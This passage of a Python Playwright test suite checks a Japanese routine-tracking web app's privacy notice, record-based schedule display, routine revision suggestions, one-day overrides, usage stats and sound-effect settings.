        sends = ["その週の日報・記録・予定の名前・タスク名・タイマーの使用回数・話し方", "過去3週間の調子と、起床・就寝の時刻", "前の週の週報とひとこと", "日報につらい言葉があったときに選んだ答え"]  # 箇条書き（D-241・D-260）
        for sel in ("#view-set-weekly", "#weekly-consent", "#view-system [data-privacy]"):
            text = page.text_content(sel)
            self.assertEqual(page.eval_on_selector_all(sel + " .send-list li", "els => els.map(e => { const c = e.cloneNode(true); for (const x of c.querySelectorAll('[hidden]')) x.remove(); return c.textContent; })"), sends, sel)
            for part in ("するときに、送信サーバーを通して、次の内容を外部のAIサービスへ送信します。", "送信した内容は、AIの学習には使われません。", "送信サーバーには保存しません。", "原則30日ほど残ります。", "それより長く残ることがあります。",
                         "日報や予定に書いた人の名前などは、そのまま送信します。", "オフにすると、"):  # 学習と、内容の守られ方（D-237）
                self.assertIn(part, text, sel)
        for word in ("最終利用日時", "招待時のメモ"):  # 送信サーバーに実際に保存しているもの
            self.assertIn(word, page.text_content("#view-system [data-privacy]"))
        body = page.evaluate("[...document.querySelectorAll('section.view')].map(e => e.textContent).join('')")
        for old in ("週次コメント", "週の日報へのひとこと", "送り先", "送ります", "今すぐ送る"):
            self.assertNotIn(old, body)

    # ---------- 毎日の時刻をその日だけ変える（D-060 ⑭） ----------
    def routine_row(self, page, date, title):
        self.show_day(page, date)
        self.open_routines(page, date)
        return "#schedule-days .schedule-day[data-date='%s'] .routine-row-item:has-text('%s')" % (date, title)

    def test_actual_times_shown_when_far_from_plan(self):
        """記録の時刻を予定の表示に反映（D-158）：1時間以上ずれた記録は記録の時刻、まだの食事が重なったら後ろへ。仕事と昼食は重なってよい。
        保存してある毎日の時刻は変えない。設定の「記録した時刻に合わせる」がオンのとき（D-229）"""
        at = lambda h, m: int(datetime(2026, 11, 9, h, m).timestamp() * 1000)
        recs = {"2026-11-09": {"wake": {"time": "09:00", "at": at(9, 0)}, "work_start": {"time": "09:20", "at": at(9, 20)},
                               "lunch": {"time": "13:30", "at": at(13, 30)}},
                "2026-11-08": {"sleep": {"time": "23:45", "at": at(23, 45)}}}
        init = "localStorage.setItem('db.records', %s); localStorage.setItem('db.prefs', '{\"followRecords\":true}');" % json.dumps(json.dumps(recs))
        page = self.clock_page(14, 0, "#schedule", init_script=init)
        routine_before = page.evaluate("localStorage.getItem('db.routine')")
        s = page.evaluate("Actual.shownFor(parseDay('2026-11-09'))")
        self.assertEqual(s["times"]["wake"], "09:00")        # 2時間遅い → 記録の時刻
        self.assertEqual(s["times"]["work_start"], "09:00")  # 20分だけ → 予定のまま
        self.assertEqual(s["times"]["lunch"], "13:30")
        self.assertEqual(s["times"]["breakfast"], "09:00")   # 07:30 の朝食は睡眠（〜09:00）と重なる → 09:00 へ
        self.assertEqual(s["moved"], {"wake": {"plan": "07:00", "kind": "actual"}, "lunch": {"plan": "12:00", "kind": "actual"},
                                      "breakfast": {"plan": "07:30", "kind": "shift"}})
        self.assertEqual(s["times"]["dinner"], "19:30")      # 重ならないものは動かさない
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-09')).lunch"), "12:00")  # 予定はそのまま
        # 予定のリスト：記録の時刻で並べ、予定の時刻を添える
        row = self.routine_row(page, "2026-11-09", "昼食")
        self.assertEqual(page.text_content(row + " .schedule-time"), "13:30")
        self.assertEqual(page.text_content(row + " .plan-note"), "（予定 12:00）")
        row = self.routine_row(page, "2026-11-09", "朝食")
        self.assertEqual(page.text_content(row + " .schedule-time"), "09:00")
        self.assertEqual(len(page.query_selector_all("#schedule-days .schedule-day[data-date='2026-11-09'] .plan-note")), 3)
        self.assertEqual(page.evaluate("localStorage.getItem('db.routine')"), routine_before)
        # 次の日（記録なし）は予定のまま
        self.assertEqual(page.evaluate("Actual.shownFor(parseDay('2026-11-10')).moved"), {})

    def test_day_follows_records_only_when_turned_on(self):
        """設定の「記録した時刻に合わせる」（D-229）：はじめはオフで、輪もリストも予定の時刻のまま。オンにすると記録の時刻。記録と毎日の時刻、見直しの提案の数え方は、どちらでも変わらない"""
        at = lambda h, m: int(datetime(2026, 11, 9, h, m).timestamp() * 1000)
        recs = {"2026-11-09": {"wake": {"time": "09:00", "at": at(9, 0)}, "lunch": {"time": "13:30", "at": at(13, 30)}},
                "2026-11-08": {"sleep": {"time": "23:45", "at": at(23, 45)}}}
        page = self.clock_page(14, 0, "#schedule", init_script="if (!localStorage.getItem('db.records')) localStorage.setItem('db.records', %s)" % json.dumps(json.dumps(recs)))
        kept = "() => [localStorage.getItem('db.records'), localStorage.getItem('db.routine')]"
        before = page.evaluate(kept)
        def lunch():
            page.evaluate("location.hash = '#schedule'")
            row = self.routine_row(page, "2026-11-09", "昼食")
            return [page.text_content(row + " .schedule-time"), page.locator(row + " .plan-note").count(), page.evaluate("Actual.shownFor(parseDay('2026-11-09')).times.breakfast")]
        ring = lambda: page.eval_on_selector_all("#day-ring path", "els => els.map(e => e.getAttribute('d'))")  # 帯の形（進む針は比べない）
        switch = lambda: [page.get_attribute("#pref-follow", "aria-checked"), page.text_content("#pref-follow")]
        self.assertEqual(lunch(), ["12:00", 0, "07:30"])
        planned = ring()
        self.assertEqual(page.evaluate("Actual.recorded(parseDay('2026-11-09')).lunch"), "13:30")  # 見直しの提案は、オフでも記録の時刻と比べる
        page.evaluate("location.hash = '#set-plan'")
        self.assertEqual(switch(), ["false", "オフ"])
        page.click("#pref-follow")
        self.assertEqual(switch(), ["true", "オン"])
        self.assertEqual(lunch(), ["13:30", 1, "09:00"])
        self.assertNotEqual(ring(), planned)
        page.reload()  # 覚えている
        page.wait_for_function("dialogue !== null")
        self.assertEqual(lunch(), ["13:30", 1, "09:00"])
        page.evaluate("location.hash = '#set-plan'")
        self.assertEqual(switch(), ["true", "オン"])
        page.click("#pref-follow")
        self.assertEqual(lunch(), ["12:00", 0, "07:30"])
        self.assertEqual(ring(), planned)
        self.assertEqual(page.evaluate(kept), before)

    def test_routine_review_suggestion(self):
        """毎日の時刻の見直しの提案（D-159・D-255）：区分ごとに直近の5日のうち3日以上、同じ向きに1時間以上ずれた → ふりかえりに案。
        新しい時刻は真ん中を30分単位に。起床は睡眠の長さを変える。「変える」は取り消せる。「このまま」はその週はもう出さない"""
        at = lambda d, h, m: int(datetime(2026, 11, d, h, m).timestamp() * 1000)
        rec = lambda d, h, m: {"time": "%02d:%02d" % (h, m), "at": at(d, h, m)}
        recs = {"2026-11-09": {"bath": rec(9, 21, 10), "wake": rec(9, 8, 10)},
                "2026-11-10": {"bath": rec(10, 21, 20), "wake": rec(10, 8, 40)},
                "2026-11-11": {"bath": rec(11, 21, 30), "wake": rec(11, 8, 20)},
                "2026-11-12": {"bath": rec(12, 21, 50), "dinner": rec(12, 21, 0)},  # 40分だけ早い入浴・1回だけの夕食は数えない
                "2026-11-13": {"bath": rec(13, 20, 50)},
                "2026-11-07": {"wake": rec(7, 10, 0)}, "2026-11-08": {"wake": rec(8, 10, 0)}}  # 休日は2回だけ → 出さない
        init = "localStorage.setItem('db.records', %s)" % json.dumps(json.dumps(recs))
        page = self.clock_page(21, 0, "#summary", day=13, init_script=init)  # 金曜の夜
        s = page.evaluate("Summary.suggestions()")
        self.assertEqual([(x["type"], x["id"], x["from"], x["value"], x["count"]) for x in s],
                         [("weekday", "wake", "07:00", "08:30", 3), ("weekday", "bath", "22:30", "21:30", 4)])
        self.assertTrue(page.is_visible("#routine-review"))
        items = page.query_selector_all("#routine-review-list .routine-review-item")
        self.assertEqual(len(items), 2)
        self.assertIn(page.text_content("[data-review='weekday|bath'] .line"),  # 候補の2つのどちらか
                      ["入浴、最近21時台が多い。ルーティンを21:30に変えるか？", "入浴は21時台の日が続いている。21:30にしておくか？"])
        self.assertEqual(page.text_content("[data-review='weekday|bath'] .routine-review-what"), "平日・入浴 22:30 → 21:30")
        self.assertEqual(page.text_content("[data-review='weekday|wake'] .routine-review-what"), "平日・起床 07:00 → 08:30（睡眠の長さを変えます）")
        # 変える：起床は睡眠の始まりはそのまま、長さで合わせる
        page.click("[data-review='weekday|wake'] .routine-review-change")
        r = json.loads(page.evaluate("localStorage.getItem('db.routine')"))
        self.assertEqual(r["weekday"]["sleep"], {"start": "23:30", "min": 540})
        self.assertIn("平日の起床を08:30にしました", page.text_content("#routine-review-toast"))
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-16')).wake"), "08:30")
        self.assertEqual(len(page.query_selector_all("#routine-review-list .routine-review-item")), 1)
        page.click("#routine-review-toast .undo")  # 取り消す
        self.assertEqual(page.evaluate("Routine.load().weekday.sleep"), {"start": "23:30", "min": 450})
        self.assertEqual(len(page.query_selector_all("#routine-review-list .routine-review-item")), 2)
        # このまま：その週は出さない（覚える）。毎日の時刻は変えない
        page.click("[data-review='weekday|bath'] .routine-review-keep")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routineReview')")), {"week": "2026-11-09", "kept": ["weekday|bath"], "seen": {"weekday|bath": at(13, 20, 50)}})
        self.assertEqual(page.evaluate("Routine.load().weekday.bath.start"), "22:30")
        self.assertEqual([x["id"] for x in page.evaluate("Summary.suggestions()")], ["wake"])
        # 次の週は、新しくずれた記録が増えたらまた出す。増えていなければ、同じ記録でもう一度は聞かない（D-255）。起床は「このまま」を押していないので出る
        monday = lambda: [x["id"] for x in page.evaluate("Summary.suggestions(new Date(2026, 10, 16, 22, 0))")]
        self.assertEqual(monday(), ["wake"])
        page.evaluate("(t) => { const all = JSON.parse(localStorage.getItem('db.records')); all['2026-11-16'] = { bath: t }; localStorage.setItem('db.records', JSON.stringify(all)); }", rec(16, 21, 0))
        self.assertEqual(monday(), ["wake", "bath"])
        # 就寝・仕事・食事の当て方：記録した側の端だけ動かす
        r = page.evaluate("""() => { const r = Routine.load();
          Summary.applyTo(r, { type: 'weekday', id: 'sleep', value: '00:30' });
          Summary.applyTo(r, { type: 'weekday', id: 'work_end', value: '19:30' });
          Summary.applyTo(r, { type: 'weekday', id: 'work_start', value: '10:00' });
          Summary.applyTo(r, { type: 'weekday', id: 'lunch', value: '13:00' });
          return { ok: Summary.applyTo(r, { type: 'holiday', id: 'work_end', value: '19:00' }), w: r.weekday }; }""")
        self.assertEqual(r["w"]["sleep"], {"start": "00:30", "min": 390})  # 起床 07:00 はそのまま
        self.assertEqual(r["w"]["work"], {"start": "10:00", "min": 570})   # 仕事終わり 19:30 はそのまま
        self.assertEqual(r["w"]["lunch"], {"start": "13:00", "min": 30})
        self.assertFalse(r["ok"])  # 休日は仕事がないので当てない
        # 黙らせている（一言を出さない）ときも、ボタンがあるので出す
        page.evaluate("document.body.classList.add('no-screen-lines')")
        self.assertTrue(page.is_visible("#routine-review"))
        # 記録が少なければ出さない
        page = self.clock_page(21, 0, "#summary", day=13)
        self.assertTrue(page.is_hidden("#routine-review"))

    def test_routine_review_on_home(self):
        """見直しの提案をホームのセリフでも（D-160）：夕食の予定（19:30）を過ぎて、その日はじめて開いたときに1回だけ。
        「変える」「このまま」。疲れた日は出さない。このままは週次サマリーの方も消える"""
        at = lambda d, h, m: int(datetime(2026, 11, d, h, m).timestamp() * 1000)
        recs = {"2026-11-%02d" % d: {"bath": {"time": "21:%02d" % m, "at": at(d, 21, m)}} for d, m in ((9, 10), (10, 20), (11, 30))}
        init = "localStorage.setItem('db.records', %s);" % json.dumps(json.dumps(recs))
        # 夕食の前は出さない
        page = self.clock_page(18, 0, day=13, init_script=init)
        self.assertTrue(page.is_hidden("#bubble-review"))
        self.assertNotIn("21:30", page.text_content("#bubble-text"))
        # 夜：提案と選択肢
        page = self.clock_page(21, 0, day=13, init_script=init)
        self.assertTrue(page.is_visible("#bubble-review"))
        self.assertIn("（平日の入浴 22:30 → 21:30）", page.text_content("#bubble-text"))
        self.assertIn("21:30", page.text_content("#bubble-text"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.scenes')"))["shown"]["routine_review"], "2026-11-13")
        page.click("#choice-review-change")
        self.assertTrue(page.is_hidden("#bubble-review"))
        self.assertEqual(page.evaluate("Routine.load().weekday.bath.start"), "21:30")
        self.assertIn("平日の入浴を21:30にしました", page.text_content("#toast"))
        self.assertIn("21:30", page.text_content("#bubble-text"))  # 変えたときの返事
        page.click("#toast .undo")
        self.assertEqual(page.evaluate("Routine.load().weekday.bath.start"), "22:30")
        # その日はもう出さない（開き直しても）
        page.evaluate("showIdle()")
        self.assertTrue(page.is_hidden("#bubble-review"))
        # このまま：その週は週次サマリーの方も出さない
        page = self.clock_page(21, 0, day=13, init_script=init)
        page.click("#choice-review-keep")
        self.assertTrue(page.is_hidden("#bubble-review"))
        self.assertEqual(page.evaluate("Routine.load().weekday.bath.start"), "22:30")
        self.assertEqual(page.evaluate("Summary.suggestions()"), [])
        # 疲れた日は出さない
        tired = "localStorage.setItem('db.reports', JSON.stringify({ '2026-11-13': { mood: 'tired', savedAt: 1 } }));"
        page = self.clock_page(21, 0, day=13, init_script=init + tired)
        self.assertTrue(page.is_hidden("#bubble-review"))

    def test_routine_override_for_one_day(self):
        page = self.clock_page(6, 0, "#schedule")
        page.click(self.routine_row(page, "2026-11-09", "起床"))
        self.assertTrue(page.is_visible("#routine-day"))
        self.assertEqual(page.text_content("#routine-day-title"), "11/9(月)の起床")
        self.assertIn("平日の時刻：07:00", page.text_content("#routine-day-base"))
        self.assertEqual(page.input_value("#routine-day-time"), "07:00")
        self.assertTrue(page.is_hidden("#routine-day-reset"))
        page.fill("#routine-day-time", "08:30")
        page.click("#routine-day-save")
        self.assertFalse(page.is_visible("#routine-day"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routineOverrides')")), {"2026-11-09": {"wake": "08:30"}})
        self.assertIn("11/9(月)の起床を08:30にしました", page.text_content("#routine-msg"))
        rows = [r[:2] for r in self.schedule_rows(page, "2026-11-09")]
        self.assertIn(["08:30", "起床"], rows)  # 「この日だけ」の札は出さない（D-131）
        self.assertEqual([r[:2] for r in self.schedule_rows(page, "2026-11-10")][0], ["07:00", "起床"])  # ほかの日はそのまま
        # ホーム：次の予定と記録ボタンの時間帯も、その日だけの時刻を使う
        page.evaluate("location.hash = '#home'")
        self.assertEqual([page.text_content(".next-time"), page.text_content(".next-title")], ["07:30", "朝食"])
        self.assertEqual(self.docked(page), ["wake", "breakfast"])  # 起床の時間帯が 5:30〜 になった（6:00 は入る）
        # この日はなし → 元に戻す
        page.evaluate("location.hash = '#schedule'")
        page.click(self.routine_row(page, "2026-11-09", "朝食"))
        page.click("#routine-day-none")
        self.open_routines(page, "2026-11-09")
        skipped = page.eval_on_selector_all("#schedule-days .schedule-day[data-date='2026-11-09'] .routine-skipped", "els => els.map(e => e.textContent)")
        self.assertEqual(skipped, ["なし朝食›"])  # 毎日の時刻の行も「›」（D-169）
        page.evaluate("location.hash = '#home'")
        self.assertNotIn("breakfast", self.docked(page))
        page.evaluate("location.hash = '#schedule'")
        page.click("#schedule-days .schedule-day[data-date='2026-11-09'] .routine-skipped")
        self.assertTrue(page.is_visible("#routine-day-reset"))
        page.click("#routine-day-reset")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routineOverrides')")), {"2026-11-09": {"wake": "08:30"}})
        # 平日の時刻と同じにしたら、上書きを消す
        page.click(self.routine_row(page, "2026-11-09", "起床"))
        page.fill("#routine-day-time", "07:00")
        page.click("#routine-day-save")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routineOverrides')")), {})

    def test_routine_override_changes_voice_plan_and_prunes_old(self):
        init = "localStorage.setItem('db.routineOverrides', JSON.stringify({ '2026-11-09': { lunch: '13:00', dinner: null }, '2026-08-01': { wake: '09:00' } }))"
        page = self.clock_page(10, 0, init_script=init)
        plan = page.evaluate("Voice.plan()")
        self.assertEqual(plan["meal:2026-11-09:lunch"]["at"], int(datetime(2026, 11, 9, 13, 30).timestamp() * 1000))
        self.assertNotIn("meal:2026-11-09:dinner", plan)  # この日はなし
        self.assertEqual(list(json.loads(page.evaluate("localStorage.getItem('db.routineOverrides')"))), ["2026-11-09"])  # 60日より前は消す

    # ---------- 内部の記録（D-060 ⑩） ----------
    def test_stats_counts_missed_skipped_unused_and_notified(self):
        rec = {"2026-11-06": {"wake": {"time": "07:00", "at": 1}, "breakfast": {"skipped": True, "at": 1}},
               "2026-11-07": {}, "2026-11-08": {"lunch": {"time": "12:10", "at": 1}}}
        notify = {"meal:2026-11-09:lunch": {"at": int(datetime(2026, 11, 9, 12, 30).timestamp() * 1000), "body": "x"},
                  "sleep:2026-11-09": {"at": int(datetime(2026, 11, 9, 23, 30).timestamp() * 1000), "body": "y"}}
        init = ("localStorage.setItem('db.records', %s); localStorage.setItem('db.notify', %s);"
                % (json.dumps(json.dumps(rec)), json.dumps(json.dumps(notify))))
        # 送信サーバーは、画面を開く前に偽物にする。開いたあとに差し替えると、Service Worker が動き出す瞬間の通信が素通りして、本物に向かって失敗する
        worker = lambda r: (r.fulfill(status=204, headers=self.CORS) if r.request.method == "OPTIONS"
                            else r.fulfill(status=200, content_type="application/json", headers=self.CORS, body='{"ok":true,"subscribed":true}'))
        page = self.clock_page(13, 0, init_script=init, routes={self.WORKER + "/**": worker})
        st = json.loads(page.evaluate("localStorage.getItem('db.stats')"))
        self.assertEqual(st["closedThrough"], "2026-11-08")
        d6 = st["days"]["2026-11-06"]
        self.assertEqual(d6["skipped"], {"breakfast": 1})
        self.assertNotIn("wake", d6["missed"])
        self.assertIn("lunch", d6["missed"])
        self.assertTrue(st["days"]["2026-11-07"]["unused"])  # 記録が1つも無い日は「使わなかった日」
        self.assertNotIn("missed", st["days"]["2026-11-07"])
        self.assertNotIn("lunch", st["days"]["2026-11-08"]["missed"])
        self.assertNotIn("break", st["days"]["2026-11-08"]["missed"])  # 休憩は数えない
        # 声掛けの数：取り消されないまま時刻を過ぎた分（すり合わせのときに数える）
        page.evaluate("localStorage.setItem('push.device', JSON.stringify({ id: 'tok', secret: '123' }));")
        page.evaluate("Voice.sync()")
        page.wait_for_function("JSON.parse(localStorage.getItem('db.stats')).days['2026-11-09']", timeout=3_000)
        st = json.loads(page.evaluate("localStorage.getItem('db.stats')"))
        self.assertEqual(st["days"]["2026-11-09"]["notified"], {"meal": 1})  # 就寝前はまだ先
        lines = page.evaluate("Stats.weekLines([parseDay('2026-11-06'), parseDay('2026-11-07'), parseDay('2026-11-08'), parseDay('2026-11-09')])")
        self.assertEqual(lines[0], "この週の声掛けの通知：食事1回")
        self.assertIn("昼食1日", lines[1])
        self.assertEqual(lines[2], "アプリを使わなかった日：1日")
        self.assertIsNone(page.query_selector("text=声掛けの通知：食事"))  # 利用者には見せない

    def test_home_line_when_same_meal_missed_three_days(self):
        rec = {d: {"wake": {"time": "07:00", "at": 1}} for d in ("2026-11-06", "2026-11-07", "2026-11-08")}
        init = "if (!localStorage.getItem('db.records')) localStorage.setItem('db.records', %s);" % json.dumps(json.dumps(rec))
        page = self.clock_page(13, 0, init_script=init)
        self.assertEqual(page.text_content("#bubble-text"), "ここ3日、朝の記録がない。食べているなら押しておけ。")  # 最初に当てはまる朝食
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertEqual(page.text_content("#bubble-text"), "ここ3日、昼の記録がない。食べているなら押しておけ。")  # 朝食はその日もう出した
        page = self.clock_page(13, 0)  # 3日続いていなければ時間帯の一言
        self.assertIn(page.text_content("#bubble-text"), self.idle_lines("day"))

    # ---------- 効果音（R8。D-139） ----------
    def played(self, page):
        """鳴らした音のファイル名（拡張子なし）を順に"""
        return [SOUND_TAGS.get(round(x["tag"]), "?") for x in page.evaluate("__audio.starts")]

    def wait_played(self, page, n):
        page.wait_for_function("(n) => __audio.starts.length >= n", arg=n, timeout=3_000)
        page.wait_for_timeout(120)  # 余計に鳴っていないかも見る。続けて押すときは同じ音の間（80ms）をあける

    def sound_prefs(self, sound):
        return "localStorage.setItem('db.prefs', JSON.stringify({ sound: %s }));" % json.dumps(sound)

    def test_sound_record_and_undo_on_home(self):
        """ホームの記録ボタンは決定の音、知らせの「取り消す」はきゅうすを開ける音。最初に触れたときに音の出口を1つ作り、消音モードに従う（ambient）。
        後ろの無音は切る。音ごとの大きさ×設定の大きさ（中）"""
        page = self.clock_page(7, 12, init_script=FAKE_AUDIO)
        self.assertEqual(page.evaluate("__audio.created"), 0)  # 開いただけでは作らない（鳴らさない）
        page.click(".act[data-record=wake]")
        self.wait_played(page, 1)
        page.click("#toast .undo")
        self.wait_played(page, 2)
        self.assertEqual(self.played(page), ["decide50", "kyusu_open"])
        self.assertEqual(page.evaluate("Sound.history.slice()"), ["decide", "open"])
        self.assertEqual(page.evaluate("__audio.created"), 1)
        self.assertEqual(page.evaluate("navigator.audioSession.type"), "ambient")
        starts = page.evaluate("__audio.starts")
        self.assertEqual([x["len"] for x in starts], [119, 119])  # 2秒 → 0.119秒
        self.assertEqual([round(x["gain"], 3) for x in starts], [0.6, 0.54])  # 決定 1×0.6、開ける 0.9×0.6（D-146）
        # きゅうすを開けるは最後の 0.05 秒で消えていく（D-146）：0.099 秒目は 0.5 のまま鳴る決定と違い、開けるは下がっている
        self.assertEqual([round(x["s99"], 2) for x in starts], [0.5, 0.19])
        # 記録済みのボタンをもう一度押しても、新しく記録しないので鳴らさない
        page.click(".act[data-record=wake]")
        self.wait_played(page, 3)
        page.click(".act[data-record=wake]")
        page.wait_for_timeout(200)
        self.assertEqual(len(page.evaluate("__audio.starts")), 3)

    def test_sound_off_plays_nothing(self):
        """音の大きさのつまみが 0 なら、押しても音の出口を作らず、何も鳴らさない"""
        page = self.clock_page(7, 12, init_script=FAKE_AUDIO + self.sound_prefs({"select": True, "volume": 0}))
        page.click(".act[data-record=wake]")
        page.click("#toast .undo")
        page.evaluate("location.hash = '#set-weekly'")
        page.wait_for_selector("#view-set-weekly", state="visible")
        page.click("#pref-weekly")
        self.assertEqual(page.evaluate("Sound.play('decide')"), False)
        page.wait_for_timeout(300)
        self.assertEqual(page.evaluate("[__audio.created, __audio.starts.length, Sound.history.length]"), [0, 0, 0])
        self.assertEqual(page.text_content("#sound-volume-value"), "オフ")

    def set_volume(self, page, v):
        """つまみを動かして離す（input → change）"""
        page.evaluate("(v) => { const r = document.getElementById('sound-volume'); r.value = String(v); r.dispatchEvent(new Event('input', { bubbles: true })); r.dispatchEvent(new Event('change', { bubbles: true })); }", v)

    def test_sound_settings_volume_slider_and_select_switch(self):
        """設定：音の大きさのつまみ（0〜100。初めは 60。0 で鳴らさない。D-142）と、選ぶときの音のオン・オフ。スイッチと帯は財布の音。
        つまみを離すとその大きさで決定の音を1回。選ぶときの音をオフにすると財布と目盛りの音だけ止まる"""
        page = self.clock_page(10, 0, "#set-calls", init_script=FAKE_AUDIO)
        page.wait_for_selector("#view-set-calls", state="visible")
        self.assertEqual([page.input_value("#sound-volume"), page.text_content("#sound-volume-value"), page.get_attribute("#pref-sound-select", "aria-checked")], ["60", "60", "true"])
        self.assertEqual(page.get_attribute("#sound-volume", "type"), "range")
        self.assertEqual(page.query_selector("#pref-sound"), None)  # オン・オフのスイッチはつまみに替えた
        def weekly_switch():  # 週報のスイッチは別の画面にある（D-266）
            page.evaluate("location.hash = '#set-weekly'")
            page.click("#pref-weekly")
            page.evaluate("location.hash = '#set-calls'")
            page.wait_for_selector("#view-set-calls", state="visible")
        weekly_switch()  # 設定のスイッチ
        self.wait_played(page, 1)
        page.click("#call-levels [data-level=high]")  # 声掛けの量の帯
        self.wait_played(page, 2)
        self.set_volume(page, 90)  # 離すと決定の音
        self.wait_played(page, 3)
        self.assertEqual(self.played(page), ["saifu_close", "saifu_close", "decide50"])
        self.assertEqual([round(x["gain"], 3) for x in page.evaluate("__audio.starts")], [1.5, 1.5, 0.9])  # 2.5×0.6、2.5×0.6、1×0.9
        self.assertEqual(page.text_content("#sound-volume-value"), "90")
        self.assertEqual(page.get_attribute("#sound-volume", "aria-valuetext"), "90")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.prefs')"))["sound"], {"select": True, "volume": 90})
        # 選ぶときの音をオフ：スイッチ・帯・目盛りは鳴らない。ほかの音は鳴る
        page.click("#pref-sound-select")
        weekly_switch()
        page.wait_for_timeout(200)
        self.assertEqual(len(page.evaluate("__audio.starts")), 3)
        self.assertEqual(page.evaluate("[Sound.play('tick'), Sound.play('select'), Sound.play('cursor')]"), [False, False, True])
        page.click("#pref-sound-select")
        self.wait_played(page, 5)
        # 0 にすると何も鳴らない（離しても鳴らさない）
        self.set_volume(page, 0)
        weekly_switch()
        page.wait_for_timeout(200)
        self.assertEqual(len(page.evaluate("__audio.starts")), 5)
        self.assertEqual(page.text_content("#sound-volume-value"), "オフ")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.prefs')"))["sound"], {"select": True, "volume": 0})

    def test_sound_settings_from_previous_version(self):
        """前の版の設定（操作の音のオン・オフ、大きさ 小・中・大）は、つまみの近い値に読み替える"""
        for old, want in [({"on": False, "select": True, "volume": "mid"}, "0"), ({"on": True, "select": False, "volume": "high"}, "90"), ({"on": True, "select": True, "volume": "low"}, "35")]:
            page = self.clock_page(10, 0, "#set-calls", init_script=FAKE_AUDIO + self.sound_prefs(old))
            page.wait_for_selector("#view-set-calls", state="visible")
            self.assertEqual(page.input_value("#sound-volume"), want, old)
            self.assertEqual(page.get_attribute("#pref-sound-select", "aria-checked"), "true" if old["select"] else "false")

    def test_sound_requested_extra_operations(self):
        """利用者が足した割り当て（D-143）：ミニタスクの「＋ 追加」で足した・週次サマリーの「反映する」＝決定、タイマーを作る・予定を足す＝決定（D-146。もとは閉める）、
        タイマーの時間を変える・予定を直す＝開ける"""
        tasks = [{"id": "a", "title": "資料", "due": None, "done": False, "createdAt": 1, "subtasks": [{"id": "s", "title": "下書き", "done": False}]}]
        page = self.clock_page(10, 0, "#tasks", init_script=FAKE_AUDIO + "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)))
        page.wait_for_selector("#view-tasks", state="visible")
        page.click("#task-list li[data-id=a] .sub-bar")
        self.wait_played(page, 1)
        page.click("#task-list li[data-id=a] .sub-add-btn")
        page.fill("#task-list li[data-id=a] .sub-add-form input", "確認")
        page.press("#task-list li[data-id=a] .sub-add-form input", "Enter")
        self.wait_played(page, 2)
        self.assertEqual(page.evaluate("Sound.history.slice()"), ["open", "open", "decide"])  # 欄を開ける（D-145）→ 足した
        # タイマー
        page = self.timer_page()
        page.evaluate("() => {" + FAKE_AUDIO + "}")  # 開いたあとに差し替える（音の出口は最初に触れたときに作るので間に合う）
        page.click("#timer-new-open")
        page.fill("#timer-new-name", "ストレッチ")
        page.fill("#timer-new-min", "10")
        page.click("#timer-new-save")
        self.wait_played(page, 2)
        page.click("#timer-list li[data-id=work] .timer-edit")
        page.fill("#timer-new-min", "30")
        page.wait_for_timeout(100)  # 同じ音は 80ms あける（人の操作ならあく）
        page.click("#timer-new-save")
        self.wait_played(page, 4)
        self.assertEqual(self.played(page), ["kyusu_open", "decide50", "kyusu_open", "kyusu_open"])  # 欄を開ける → 作った（決定。D-146）、欄を開ける → 変えた
        # 週次サマリーの「反映する」
        page = self.clock_page(10, 0, "#summary", init_script=FAKE_AUDIO)
        page.wait_for_selector("#view-summary", state="visible")
        page.evaluate(self.SUMMARY_EVENTS, [[18, 11, 30, 12, 52, "昼の打ち合わせ"]])
        page.evaluate("Summary.render()")
        page.click("#summary-problems .summary-fix")
        page.click("#summary-apply")
        page.click("#confirm-ok")
        self.wait_played(page, 2)
        self.assertEqual(page.evaluate("Sound.history.slice()"), ["select", "decide"])  # 案を選ぶ（D-145）→ 反映した
        # 予定を足す・直す・消す（消したあとの取り消し）
        page = self.clock_page(10, 0, "#schedule", init_script=FAKE_AUDIO)
        page.wait_for_selector("#view-schedule", state="visible")
        page.click("#event-add-open")
        page.fill("#event-title", "歯医者")
        page.fill("#event-start", "17:30")
        page.fill("#event-end", "18:00")
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        self.wait_played(page, 2)
        page.click("#schedule-days .schedule-day[data-date='2026-11-09'] .event-row")
        page.fill("#event-title", "歯医者（検診）")
        page.wait_for_timeout(100)
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        self.wait_played(page, 4)
        self.assertEqual([e["title"] for e in json.loads(page.evaluate("localStorage.getItem('db.events')"))], ["歯医者（検診）"])
        self.assertEqual(page.evaluate("Sound.history.slice()"), ["open", "decide", "open", "open"])  # 開ける → 足した（決定。D-146）→ 開ける → 直した
        page.click("#schedule-days .schedule-day[data-date='2026-11-09'] .event-row")
        page.wait_for_timeout(100)  # 同じ音は 80ms あけないと鳴らさない（S-07）
        page.click("#event-delete")
        page.click("#confirm-ok")
        page.wait_for_selector("#schedule-toast:not([hidden])", timeout=3_000)
        page.wait_for_timeout(100)
        page.click("#schedule-toast .undo")
        self.wait_played(page, 7)
        self.assertEqual(page.evaluate("Sound.history.slice(4)"), ["open", "open", "open"])  # 開ける → 消した（R8）→ 取り消した（R8）

    def test_sound_tasks(self):
        """タスク：追加の保存＝決定、完了＝決定（D-146）、削除＝開ける。ミニタスクの欄を開ける＝開ける・閉じる＝閉める、ミニタスクの完了＝決定（D-146）。フォームの帯＝財布"""
        tasks = [{"id": "a", "title": "資料", "due": None, "done": False, "createdAt": 1,
                  "subtasks": [{"id": "s", "title": "下書き", "done": False}, {"id": "t", "title": "確認", "done": False}]}]
        page = self.clock_page(10, 0, "#tasks", init_script=FAKE_AUDIO + "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)))
        page.wait_for_selector("#view-tasks", state="visible")
        page.click("#task-list li[data-id=a] .sub-bar")
        self.wait_played(page, 1)
        page.click("#task-list li[data-id=a] .sub-row[data-sub=s] .sub-check")
        self.wait_played(page, 2)
